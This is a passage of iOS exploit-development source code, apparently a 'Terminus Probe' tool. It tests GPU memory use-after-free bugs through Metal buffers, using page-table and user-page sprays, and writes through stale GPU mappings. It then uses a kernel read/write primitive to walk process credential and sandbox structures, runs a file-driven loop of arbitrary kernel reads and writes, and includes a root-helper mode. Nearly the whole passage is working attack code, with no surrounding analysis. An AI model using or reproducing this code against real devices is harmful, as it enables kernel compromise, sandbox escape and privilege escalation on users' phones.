                    touched = (((uint32_t*)victim.contents)[0] == 0x11111111u);
                }
            }
            if (!touched) { add([NSString stringWithFormat:@"pte: trial=%d touch-fail", trial]); continue; }
            long delta = (long)(victimAddr - keeperAddr);
            /* Force many page-table page allocations: 16 x 512 MiB sparse mappings, touch one byte per 32 MiB. */
            size_t chunkSize = 512ULL << 20;
            enum { kChunks = 16 };
            uint8_t* regs[kChunks];
            int nregs = 0;
            for (int ci = 0; ci < kChunks; ++ci) {
                uint8_t* p = mmap(NULL, chunkSize, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
                if (p == MAP_FAILED) {
                    if (ci == 0) add([NSString stringWithFormat:@"pte: mmap chunk failed errno=%d", errno]);
                    break;
                }
                regs[nregs++] = p;
            }
            if (nregs == 0) break;
            size_t touches = 0;
            for (int ci = 0; ci < nregs; ++ci) {
                for (size_t off = 0; off < chunkSize; off += (32ULL << 20)) { regs[ci][off] = 0x55; touches++; }
            }
            /* Also touch all 16KB pages in first 32MB to fill one L3 table with PTEs. */
            for (size_t off = 0; off < (32ULL << 20); off += 0x4000ULL) regs[0][off] = 0x66;

            id<MTLCommandBuffer> dcb = [q commandBuffer];
            id<MTLComputeCommandEncoder> denc = [dcb computeCommandEncoder];
            [denc setComputePipelineState:dumpPso];
            [denc setBuffer:keeper offset:0 atIndex:0];
            [denc setBytes:&delta length:sizeof(delta) atIndex:1];
            [denc setBuffer:outBuf offset:0 atIndex:2];
            [denc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
            [denc endEncoding];
            [dcb commit];
            [dcb waitUntilCompleted];
            const uint32_t* w = (const uint32_t*)outBuf.contents;
            int nz = 0;
            NSMutableString* first = [NSMutableString string];
            for (int i = 0; i < 4096; ++i) {
                if (w[i]) {
                    if (nz < 10) [first appendFormat:@"[%d]=%08x ", i, w[i]];
                    nz++;
                }
            }
            add([NSString stringWithFormat:@"pte: trial=%d chunks=%d touches=%zu victim=%#llx status=%ld nz=%d %@", trial, nregs, touches,
                 (unsigned long long)victimAddr, (long)dcb.status, nz, first]);
            for (int ci = 0; ci < nregs; ++ci) munmap(regs[ci], chunkSize);
        }
        add(@"pte: done");
    }
}

static void ProbeRunNocopy(uint64_t slide, void (^add)(NSString*)) {
    (void)slide;
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        id<MTLCommandQueue> q = dev ? [dev newCommandQueue] : nil;
        if (!dev || !q) {
            add(@"nocopy: no Metal");
            return;
        }
        NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                         "kernel void touch(device uint *b [[buffer(0)]], constant uint &idx [[buffer(1)]], constant uint &val [[buffer(2)]]) { b[idx] = val; }\n"
                         "kernel void peek(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], device uint *out [[buffer(2)]]) { device uint *p = (device uint *)((device char *)b + delta); out[0] = *p; }\n"
                         "kernel void dump16k(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], device uint *out [[buffer(2)]]) { device uint *p = (device uint *)((device char *)b + delta); for (uint i = 0; i < 4096; ++i) out[i] = p[i]; }\n";
        NSError* err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
        id<MTLComputePipelineState> touchPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"touch"] error:nil] : nil;
        id<MTLComputePipelineState> peekPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"peek"] error:nil] : nil;
        id<MTLComputePipelineState> dumpPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"dump16k"] error:nil] : nil;
        if (!touchPso || !peekPso || !dumpPso) {
            add(@"nocopy: pipeline fail");
            return;
        }
        id<MTLBuffer> keeper = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        id<MTLBuffer> outBuf = [dev newBufferWithLength:0x7000 options:MTLResourceStorageModeShared];
        uint64_t keeperAddr = (uint64_t)keeper.gpuAddress;
        add([NSString stringWithFormat:@"nocopy: keeper gpu=%#llx", (unsigned long long)keeperAddr]);

        for (int trial = 0; trial < 8; ++trial) {
            uint8_t* region = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
            if (region == MAP_FAILED) {
                add(@"nocopy: mmap failed");
                return;
            }
            memset(region, 0x77, 0x4000);
            ((uint32_t*)region)[0] = 0x12345678u;
            uint64_t victimAddr = 0;
            BOOL touched = NO;
            @autoreleasepool {
                id<MTLBuffer> victim = [dev newBufferWithBytesNoCopy:region
                                                              length:0x4000
                                                             options:MTLResourceStorageModeShared
                                                         deallocator:nil];
                if (!victim) {
                    add([NSString stringWithFormat:@"nocopy: trial=%d newBufferWithBytesNoCopy returned nil", trial]);
                    munmap(region, 0x4000);
                    continue;
                }
                victimAddr = (uint64_t)victim.gpuAddress;
                uint32_t idx = 0, val = 0x11111111u;
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
                [enc setComputePipelineState:touchPso];
                [enc setBuffer:victim offset:0 atIndex:0];
                [enc setBytes:&idx length:sizeof(idx) atIndex:1];
                [enc setBytes:&val length:sizeof(val) atIndex:2];
                [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                [enc endEncoding];
                [cb commit];
                [cb waitUntilCompleted];
                touched = (((uint32_t*)region)[0] == 0x11111111u);
            }
            /* Metal buffer released (UAT unmap); now free the physical page to the kernel allocator. */
            int mr = munmap(region, 0x4000);
            add([NSString stringWithFormat:@"nocopy: trial=%d victim=%#llx touched=%d munmap=%d", trial,
                 (unsigned long long)victimAddr, touched, mr]);

            /* Page-table spray: 12 x 512MiB chunks, touch one byte per 32MiB + fill first L3 range. */
            size_t chunkSize = 512ULL << 20;
            enum { kChunks = 12 };
            uint8_t* regs[kChunks];
            int nregs = 0;
            for (int ci = 0; ci < kChunks; ++ci) {
                uint8_t* p = mmap(NULL, chunkSize, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
                if (p == MAP_FAILED) break;
                regs[nregs++] = p;
            }
            for (int ci = 0; ci < nregs; ++ci) {
                for (size_t off = 0; off < chunkSize; off += (32ULL << 20)) regs[ci][off] = 0x55;
            }
            if (nregs > 0) {
                for (size_t off = 0; off < (32ULL << 20); off += 0x4000ULL) regs[0][off] = 0x66;
            }
            long delta = (long)(victimAddr - keeperAddr);
            id<MTLCommandBuffer> dcb = [q commandBuffer];
            id<MTLComputeCommandEncoder> denc = [dcb computeCommandEncoder];
            [denc setComputePipelineState:dumpPso];
            [denc setBuffer:keeper offset:0 atIndex:0];
            [denc setBytes:&delta length:sizeof(delta) atIndex:1];
            [denc setBuffer:outBuf offset:0 atIndex:2];
            [denc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
            [denc endEncoding];
            [dcb commit];
            [dcb waitUntilCompleted];
            const uint32_t* w = (const uint32_t*)outBuf.contents;
            int nz = 0;
            NSMutableString* first = [NSMutableString string];
            for (int i = 0; i < 4096; ++i) {
                if (w[i]) {
                    if (nz < 10) [first appendFormat:@"[%d]=%08x ", i, w[i]];
                    nz++;
                }
            }
            add([NSString stringWithFormat:@"nocopy: trial=%d chunks=%d dump status=%ld nz=%d %@", trial, nregs, (long)dcb.status, nz, first]);
            for (int ci = 0; ci < nregs; ++ci) munmap(regs[ci], chunkSize);
        }
        add(@"nocopy: done");
    }
}

static void ProbeRunNocopy2(uint64_t slide, void (^add)(NSString*)) {
    (void)slide;
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        id<MTLCommandQueue> q = dev ? [dev newCommandQueue] : nil;
        if (!dev || !q) {
            add(@"nocopy2: no Metal");
            return;
        }
        NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                         "kernel void touch(device uint *b [[buffer(0)]], constant uint &idx [[buffer(1)]], constant uint &val [[buffer(2)]]) { b[idx] = val; }\n"
                         "kernel void dump16k(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], device uint *out [[buffer(2)]]) { device uint *p = (device uint *)((device char *)b + delta); for (uint i = 0; i < 4096; ++i) out[i] = p[i]; }\n"
                         "kernel void poke(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], constant uint &val [[buffer(2)]], device uint *out [[buffer(3)]]) { device uint *p = (device uint *)((device char *)b + delta); *p = val; out[0] = *p; }\n";
        NSError* err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
        id<MTLComputePipelineState> touchPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"touch"] error:nil] : nil;
        id<MTLComputePipelineState> dumpPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"dump16k"] error:nil] : nil;
        id<MTLComputePipelineState> pokePso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"poke"] error:nil] : nil;
        if (!touchPso || !dumpPso || !pokePso) {
            add(@"nocopy2: pipeline fail");
            return;
        }
        id<MTLBuffer> keeper = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        id<MTLBuffer> outBuf = [dev newBufferWithLength:0x7000 options:MTLResourceStorageModeShared];
        uint64_t keeperAddr = (uint64_t)keeper.gpuAddress;
        add([NSString stringWithFormat:@"nocopy2: keeper gpu=%#llx", (unsigned long long)keeperAddr]);

        for (int trial = 0; trial < 8; ++trial) {
            int variant = trial % 4;
            uint8_t* region = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
            if (region == MAP_FAILED) { add(@"nocopy2: mmap failed"); return; }
            memset(region, 0x77, 0x4000);
            ((uint32_t*)region)[0] = 0x12345678u;
            uint64_t victimAddr = 0;
            BOOL touched = NO;
            @autoreleasepool {
                id<MTLBuffer> victim = [dev newBufferWithBytesNoCopy:region length:0x4000 options:MTLResourceStorageModeShared deallocator:nil];
                if (!victim) { add(@"nocopy2: nil victim"); munmap(region, 0x4000); continue; }
                victimAddr = (uint64_t)victim.gpuAddress;
                uint32_t idx = 0, val = 0x11111111u;
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
                [enc setComputePipelineState:touchPso];
                [enc setBuffer:victim offset:0 atIndex:0];
                [enc setBytes:&idx length:sizeof(idx) atIndex:1];
                [enc setBytes:&val length:sizeof(val) atIndex:2];
                [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                [enc endEncoding];
                [cb commit];
                [cb waitUntilCompleted];
                touched = (((uint32_t*)region)[0] == 0x11111111u);
            }
            if (variant == 0) {
                munmap(region, 0x4000);
            } else if (variant == 1) {
                usleep(50 * 1000);
                munmap(region, 0x4000);
            } else if (variant == 2) {
                munmap(region, 0x4000);
                usleep(200 * 1000);
            } else {
                usleep(300 * 1000);
                munmap(region, 0x4000);
                usleep(50 * 1000);
            }
            /* User-page spray: 8192 pages (128 MiB), every page gets a unique first word. */
            enum { kNPages = 8192 };
            size_t sprayLen = (size_t)kNPages * 0x4000u;
            uint8_t* spray = mmap(NULL, sprayLen, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
            if (spray == MAP_FAILED) { add(@"nocopy2: spray mmap failed"); continue; }
            for (int i = 0; i < kNPages; ++i) {
                uint8_t* pg = spray + (size_t)i * 0x4000u;
                memset(pg, 0x44, 0x4000);
                ((uint32_t*)pg)[0] = 0x44440000u + (uint32_t)i;
            }
            long delta = (long)(victimAddr - keeperAddr);
            id<MTLCommandBuffer> dcb = [q commandBuffer];
            id<MTLComputeCommandEncoder> denc = [dcb computeCommandEncoder];
            [denc setComputePipelineState:dumpPso];
            [denc setBuffer:keeper offset:0 atIndex:0];
            [denc setBytes:&delta length:sizeof(delta) atIndex:1];
            [denc setBuffer:outBuf offset:0 atIndex:2];
            [denc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
            [denc endEncoding];
            [dcb commit];
            [dcb waitUntilCompleted];
            const uint32_t* w = (const uint32_t*)outBuf.contents;
            int nz = 0, markerIdx = -1;
            for (int i = 0; i < 4096; ++i) {
                if (w[i]) nz++;
                if (w[i] >= 0x44440000u && w[i] < 0x44440000u + (uint32_t)kNPages) markerIdx = i;
            }
            add([NSString stringWithFormat:@"nocopy2: trial=%d variant=%d victim=%#llx touched=%d status=%ld nz=%d w0=%08x w1=%08x markerIdx=%d",
                 trial, variant, (unsigned long long)victimAddr, touched, (long)dcb.status, nz, w[0], w[1], markerIdx]);
            if (markerIdx >= 0 && markerIdx == 0) {
                uint32_t marker = 0xC0FFEE04u;
                id<MTLCommandBuffer> pcb = [q commandBuffer];
                id<MTLComputeCommandEncoder> penc = [pcb computeCommandEncoder];
                [penc setComputePipelineState:pokePso];
                [penc setBuffer:keeper offset:0 atIndex:0];
                [penc setBytes:&delta length:sizeof(delta) atIndex:1];
                [penc setBytes:&marker length:sizeof(marker) atIndex:2];
                [penc setBuffer:outBuf offset:0 atIndex:3];
                [penc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                [penc endEncoding];
                [pcb commit];
                [pcb waitUntilCompleted];
                int idx = (int)(w[0] - 0x44440000u);
                uint32_t after = (idx >= 0 && idx < kNPages) ? ((uint32_t*)(spray + (size_t)idx * 0x4000u))[0] : 0;
                add([NSString stringWithFormat:@"nocopy2: POUNCE trial=%d idx=%d cpu_after=%08x out=%08x status=%ld", trial, idx, after, ((const uint32_t*)outBuf.contents)[0], (long)pcb.status]);
            }
            munmap(spray, sprayLen);
        }
        add(@"nocopy2: done");
    }
}

static pid_t ProbeFindPidByName(const char* want) {
    if (!want || !*want) return -1;
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0 };
    size_t size = 0;
    if (sysctl(mib, 4, NULL, &size, NULL, 0) != 0 || size == 0) return -1;
    struct kinfo_proc* list = (struct kinfo_proc*)malloc(size);
    if (!list) return -1;
    pid_t found = -1;
    if (sysctl(mib, 4, list, &size, NULL, 0) == 0) {
        size_t count = size / sizeof(struct kinfo_proc);
        for (size_t i = 0; i < count; ++i) {
            if (strncmp(list[i].kp_proc.p_comm, want, sizeof(list[i].kp_proc.p_comm)) == 0) {
                found = list[i].kp_proc.p_pid;
                break;
            }
        }
    }
    free(list);
    return found;
}

static void ProbeSbxDump(const char* tag, uint64_t base, size_t bytes, void (^add)(NSString*)) {
    if (!base) {
        add([NSString stringWithFormat:@"sbx %s: no base", tag]);
        return;
    }
    uint8_t buf[512];
    size_t n = bytes > sizeof(buf) ? sizeof(buf) : bytes;
    int st = krw_kreadbuf(base, buf, n);
    if (st != KRWStatusOK) {
        add([NSString stringWithFormat:@"sbx %s: read failed st=%d err=%@", tag, st, krw_last_error()]);
        return;
    }
    for (size_t off = 0; off < n; off += 32) {
        NSMutableString* line = [NSMutableString stringWithFormat:@"sbx %s+%03zx:", tag, off];
        size_t end = off + 32 < n ? off + 32 : n;
        for (size_t i = off; i < end; i += 8) {
            uint64_t v = 0;
            memcpy(&v, buf + i, (end - i) >= 8 ? 8 : (end - i));
            [line appendFormat:@" %016llx", (unsigned long long)v];
        }
        add(line);
    }
}

static uint64_t ProbeSbxWalk(const char* tag, pid_t pid, uint32_t vaBits, void (^add)(NSString*)) {
    uint64_t proc = 0;
    int fst = krw_find_proc((uint32_t)pid, &proc);
    if (fst != KRWStatusOK || !proc) {
        add([NSString stringWithFormat:@"sbx %s: pid=%d find_proc failed st=%d err=%@", tag, pid, fst, krw_last_error()]);
        return 0;
    }
    add([NSString stringWithFormat:@"sbx %s: pid=%d proc=0x%llx vaBits=%u", tag, pid, (unsigned long long)proc, vaBits]);
    ProbeSbxDump("proc", proc, 0x80, add);
    uint64_t raw = 0;
    if (!ProbeReadU64(proc + 0x18, &raw)) { add([NSString stringWithFormat:@"sbx %s: proc+0x18 read failed", tag]); return 0; }
    uint64_t procRO = krw_access_pointer(raw, vaBits);
    add([NSString stringWithFormat:@"sbx %s: proc+0x18 raw=0x%llx proc_ro=0x%llx", tag, (unsigned long long)raw, (unsigned long long)procRO]);
    ProbeSbxDump("proc_ro", procRO, 0x80, add);
    if (!ProbeReadU64(procRO + 0x30, &raw)) { add([NSString stringWithFormat:@"sbx %s: proc_ro+0x30 read failed", tag]); return 0; }
    uint64_t ucred = krw_access_pointer(raw, vaBits);
    add([NSString stringWithFormat:@"sbx %s: proc_ro+0x30 raw=0x%llx ucred=0x%llx", tag, (unsigned long long)raw, (unsigned long long)ucred]);
    ProbeSbxDump("ucred", ucred, 0xa0, add);
    if (!ProbeReadU64(ucred + 0x78, &raw)) { add([NSString stringWithFormat:@"sbx %s: ucred+0x78 read failed", tag]); return 0; }
    uint64_t label = krw_access_pointer(raw, vaBits);
    add([NSString stringWithFormat:@"sbx %s: ucred+0x78 raw=0x%llx label=0x%llx", tag, (unsigned long long)raw, (unsigned long long)label]);
    ProbeSbxDump("label", label, 0x60, add);
    if (!ProbeReadU64(label + 0x10, &raw)) { add([NSString stringWithFormat:@"sbx %s: label+0x10 read failed", tag]); return 0; }
    uint64_t sandbox = krw_access_pointer(raw, vaBits);
    add([NSString stringWithFormat:@"sbx %s: label+0x10 raw=0x%llx sandbox=0x%llx", tag, (unsigned long long)raw, (unsigned long long)sandbox]);
    ProbeSbxDump("sandbox", sandbox, 0x100, add);
    uint64_t policyStateRaw = 0;
    if (ProbeReadU64(sandbox + 0x18, &policyStateRaw)) {
        uint64_t policyState = krw_access_pointer(policyStateRaw, vaBits);
        add([NSString stringWithFormat:@"sbx %s: sandbox+0x18 raw=0x%llx decoded=0x%llx", tag, (unsigned long long)policyStateRaw, (unsigned long long)policyState]);
        if (krw_is_kernel_address(policyState)) ProbeSbxDump("pstate", policyState, 0x40, add);
    }
    uint64_t p0Raw = 0;
    if (ProbeReadU64(sandbox + 0x0, &p0Raw)) {
        uint64_t p0 = krw_access_pointer(p0Raw, vaBits);
        add([NSString stringWithFormat:@"sbx %s: sandbox+0x00 raw=0x%llx decoded=0x%llx", tag, (unsigned long long)p0Raw, (unsigned long long)p0]);
        if (krw_is_kernel_address(p0)) ProbeSbxDump("p0", p0, 0x60, add);
    }
    return sandbox;
}

static void ProbeSbxProcessCommands(NSString* docs, uint32_t vaBits, void (^add)(NSString*)) {
    NSString* walkIn = [docs stringByAppendingPathComponent:@"sbx-walk.txt"];
    if (access(walkIn.fileSystemRepresentation, F_OK) == 0) {
        NSString* text = [NSString stringWithContentsOfFile:walkIn encoding:NSUTF8StringEncoding error:nil] ?: @"";
        unlink(walkIn.fileSystemRepresentation);
        for (NSString* rawLine in [text componentsSeparatedByCharactersInSet:[NSCharacterSet newlineCharacterSet]]) {
            NSString* line = [rawLine stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
            if (!line.length || [line hasPrefix:@"#"]) continue;
            NSArray<NSString*>* toks = [line componentsSeparatedByCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
            if (!toks.count) continue;
            NSString* tag = toks.count > 1 ? toks[1] : [NSString stringWithFormat:@"pid%@", toks[0]];
            int pid = atoi(toks[0].UTF8String);
            if (pid > 0) ProbeSbxWalk(tag.UTF8String, (pid_t)pid, vaBits, add);
        }
        [@"done\n" writeToFile:[docs stringByAppendingPathComponent:@"sbx-walk-result.txt"] atomically:YES encoding:NSUTF8StringEncoding error:nil];
        add(@"sbx: processed walk commands");
    }
    NSString* writeIn = [docs stringByAppendingPathComponent:@"sbx-write.txt"];
    if (access(writeIn.fileSystemRepresentation, F_OK) == 0) {
        NSString* text = [NSString stringWithContentsOfFile:writeIn encoding:NSUTF8StringEncoding error:nil] ?: @"";
        NSMutableString* out = [NSMutableString string];
        for (NSString* rawLine in [text componentsSeparatedByCharactersInSet:[NSCharacterSet newlineCharacterSet]]) {
            NSString* line = [rawLine stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
            if (!line.length || [line hasPrefix:@"#"]) continue;
            NSArray<NSString*>* parts = [line componentsSeparatedByCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
            NSMutableArray<NSString*>* toks = [NSMutableArray array];
            for (NSString* p in parts) if (p.length) [toks addObject:p];
            if (toks.count < 2) { [out appendFormat:@"bad line: %@\n", line]; continue; }
            uint64_t addr = strtoull(toks[0].UTF8String, NULL, 16);
            uint64_t val = strtoull(toks[1].UTF8String, NULL, 16);
            errno = 0;
            int st = krw_kwrite64(addr, val);
            uint64_t back = 0;
            BOOL readOK = ProbeReadU64(addr, &back);
            [out appendFormat:@"write 0x%llx = 0x%llx -> st=%d readOK=%d back=0x%llx err=%@\n",
                (unsigned long long)addr, (unsigned long long)val, st, readOK, (unsigned long long)back, krw_last_error()];
        }
        unlink(writeIn.fileSystemRepresentation);
        [[out copy] writeToFile:[docs stringByAppendingPathComponent:@"sbx-write-result.txt"] atomically:YES encoding:NSUTF8StringEncoding error:nil];
        add([NSString stringWithFormat:@"sbx: processed write commands: %@", out]);
    }
    NSString* readIn = [docs stringByAppendingPathComponent:@"sbx-read.txt"];
    if (access(readIn.fileSystemRepresentation, F_OK) == 0) {
        NSString* text = [NSString stringWithContentsOfFile:readIn encoding:NSUTF8StringEncoding error:nil] ?: @"";
        NSMutableString* out = [NSMutableString string];
        for (NSString* rawLine in [text componentsSeparatedByCharactersInSet:[NSCharacterSet newlineCharacterSet]]) {
            NSString* line = [rawLine stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
            if (!line.length || [line hasPrefix:@"#"]) continue;
            NSArray<NSString*>* parts = [line componentsSeparatedByCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
            NSMutableArray<NSString*>* toks = [NSMutableArray array];
            for (NSString* p in parts) if (p.length) [toks addObject:p];
            if (toks.count < 2) { [out appendFormat:@"bad line: %@\n", line]; continue; }
            uint64_t addr = strtoull(toks[0].UTF8String, NULL, 16);
            unsigned long len = strtoul(toks[1].UTF8String, NULL, 0);
            if (len > 256) len = 256;
            uint8_t buf[256] = {0};
            int st = krw_kreadbuf(addr, buf, len);
            [out appendFormat:@"read 0x%llx len=%lu -> st=%d err=%@\n", (unsigned long long)addr, len, st, krw_last_error()];
            if (st == KRWStatusOK) {
                for (unsigned long off = 0; off < len; off += 16) {
                    [out appendFormat:@"%016llx:", (unsigned long long)(addr + off)];
                    for (unsigned long i = off; i < off + 16 && i < len; ++i) [out appendFormat:@" %02x", buf[i]];
                    [out appendString:@"\n"];
                }
            }
        }
        unlink(readIn.fileSystemRepresentation);
        [[out copy] writeToFile:[docs stringByAppendingPathComponent:@"sbx-read-result.txt"] atomically:YES encoding:NSUTF8StringEncoding error:nil];
        add(@"sbx: processed read commands");
    }
}

void ProbeRun(NSString* mode, void (^completion)(BOOL, NSString*)) {
    void (^finish)(BOOL, NSString*) = [completion copy];
    NSString* probeMode = [mode copy] ?: @"full";
    BOOL doSbx = [probeMode isEqualToString:@"sbx"];
    BOOL doAGX = ![probeMode isEqualToString:@"sptm"] && !doSbx;
    BOOL doSPTM = [probeMode isEqualToString:@"full"] || [probeMode isEqualToString:@"sptm"];
    BOOL doMetal = [probeMode isEqualToString:@"full"] || [probeMode isEqualToString:@"metal"];
    BOOL doStorm = [probeMode isEqualToString:@"full"] || [probeMode isEqualToString:@"churn"];
    BOOL doChurn = doStorm || [probeMode isEqualToString:@"ctxid"];
    BOOL doDeath = [probeMode isEqualToString:@"death"];
    BOOL doReset = [probeMode isEqualToString:@"reset"];
    BOOL doIdle = [probeMode isEqualToString:@"idle"];
    BOOL doWriteH = [probeMode isEqualToString:@"writeh"];
    BOOL doSlots = [probeMode isEqualToString:@"slots"];
    BOOL doWatch = [probeMode isEqualToString:@"watch"];
    BOOL doSleepWatch = [probeMode isEqualToString:@"sleepwatch"];
    BOOL doStale = [probeMode isEqualToString:@"stale"];
    BOOL doRace = [probeMode isEqualToString:@"race"];
    BOOL doReuse = [probeMode isEqualToString:@"reuse"];
    BOOL doReclaim = [probeMode isEqualToString:@"reclaim"];
    BOOL doPte = [probeMode isEqualToString:@"pte"];
    BOOL doNocopy = [probeMode isEqualToString:@"nocopy"];
    BOOL doNocopy2 = [probeMode isEqualToString:@"nocopy2"];
    BOOL doRoot = [probeMode isEqualToString:@"root"] || doSbx;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      ProbeReportReset();
      NSMutableArray<NSString*>* lines = [NSMutableArray array];
      void (^add)(NSString*) = ^(NSString* line) {
        os_log_with_type(OS_LOG_DEFAULT, OS_LOG_TYPE_DEFAULT, "[Probe] %{public}@", line);
        ProbeReportAppend(line);
        @synchronized (lines) {
          [lines addObject:line];
        }
      };
      add([NSString stringWithFormat:@"=== Terminus Probe start (mode=%@) ===", probeMode]);
      char machine[64] = {0};
      size_t machineSize = sizeof(machine);
      sysctlbyname("hw.machine", machine, &machineSize, NULL, 0);
      char build[64] = {0};
      size_t buildSize = sizeof(build);
      sysctlbyname("kern.osversion", build, &buildSize, NULL, 0);
      add([NSString stringWithFormat:@"device=%s build=%s", machine, build]);
      add([@"counters@start " stringByAppendingString:ProbeCountersSummary()]);

      int status = krw_init(^(NSString* line) {
        add([NSString stringWithFormat:@"krw: %@", line]);
      });
      if (status != KRWStatusOK) {
        add([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
        krw_deinit();
        add([@"counters@end " stringByAppendingString:ProbeCountersSummary()]);
        NSString* report = [lines componentsJoinedByString:@"\n"];
        finish(NO, report);
        return;
      }
      KRWInfo info = krw_info();
      add([NSString stringWithFormat:@"slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (doRoot) {
        NSString* layoutError = nil;
        if (!RCDemoResolveTarget(&layoutError)) {
          add([NSString stringWithFormat:@"root: layout resolution failed: %@", layoutError ?: @"unknown"]);
        } else {
          NSError* rootError = nil;
          BOOL rootPassed = krw_duo_root_call(^(NSString* line) {
            add([@"root: " stringByAppendingString:line]);
          }, &rootError);
          add([NSString stringWithFormat:@"root: result=%d error=%@", rootPassed, rootError.localizedDescription ?: @"none"]);
          NSString* helperStatusPath = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject stringByAppendingPathComponent:@"helper-status.txt"];
          NSString* helperStatus = nil;
          for (int wait = 0; wait < 25; ++wait) {
            sleep(1);
            helperStatus = [NSString stringWithContentsOfFile:helperStatusPath encoding:NSUTF8StringEncoding error:nil];
            if ([helperStatus containsString:@"ROOT_HELPER_DONE"]) break;
          }
          add([NSString stringWithFormat:@"root: helper-status=%@", helperStatus ? [helperStatus stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet] : @"ABSENT"]);
          if (krw_duo_worker_io_quarantined()) {
            add(@"root: QUARANTINED - keeping the app and KRW alive; reboot the phone");
            add(@"=== Terminus Probe quarantined ===");
            NSString* report = [lines componentsJoinedByString:@"\n"];
            NSString* path = ProbeReportPath();
            if (path) [report writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:nil];
            return;
          }
        }
      }
      if (doSbx) {
        NSString* docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString* helperStatusPath = [docs stringByAppendingPathComponent:@"helper-status.txt"];
        NSString* helperStatus = [NSString stringWithContentsOfFile:helperStatusPath encoding:NSUTF8StringEncoding error:nil] ?: @"";
        int helperPid = 0;
        NSRange pidRange = [helperStatus rangeOfString:@"pid="];
        if (pidRange.location != NSNotFound) {
            helperPid = atoi(helperStatus.UTF8String + pidRange.location + pidRange.length);
        }
        uint32_t vaBits = ((info.kernelBase >> 40) == UINT64_C(0xffffff)) ? 39 : 42;
        add([NSString stringWithFormat:@"sbx: start vaBits=%u helperPid=%d selfPid=%d", vaBits, helperPid, getpid()]);
        if (helperPid > 0) ProbeSbxWalk("helper", (pid_t)helperPid, vaBits, add);
        ProbeSbxWalk("self", getpid(), vaBits, add);
        pid_t sbPid = ProbeFindPidByName("SpringBoard");
        add([NSString stringWithFormat:@"sbx: SpringBoard pid=%d", sbPid]);
        if (sbPid > 0) ProbeSbxWalk("SpringBoard", sbPid, vaBits, add);
        pid_t nesPid = ProbeFindPidByName("nesessionmanager");
        add([NSString stringWithFormat:@"sbx: nesessionmanager pid=%d", nesPid]);
        if (nesPid > 0) ProbeSbxWalk("nesessionmanager", nesPid, vaBits, add);
        NSString* readyPath = [docs stringByAppendingPathComponent:@"sbx-interactive-status.txt"];
        [@"READY\n" writeToFile:readyPath atomically:YES encoding:NSUTF8StringEncoding error:nil];
        add(@"sbx: interactive READY");
        for (int iter = 0; iter < 18000; ++iter) {
            NSString* exitPath = [docs stringByAppendingPathComponent:@"sbx-exit.txt"];
            if (access(exitPath.fileSystemRepresentation, F_OK) == 0) {
                add(@"sbx: exit requested");
                break;
            }
            ProbeSbxProcessCommands(docs, vaBits, add);
            usleep(200000);
        }
        NSString* stopPath = [docs stringByAppendingPathComponent:@"sbx-stop.txt"];
        [@"stop\n" writeToFile:stopPath atomically:YES encoding:NSUTF8StringEncoding error:nil];
        add(@"sbx: stop signaled");
      }
      if (doAGX) {
        add(ProbeRead(@"agx-uat-flag(0xdb98c0)", kProbeAGXFlag, info.kernelSlide, 8));
        add(ProbeRead(@"agx-registerContextID", kProbeAGXRegisterContextID, info.kernelSlide, 16));
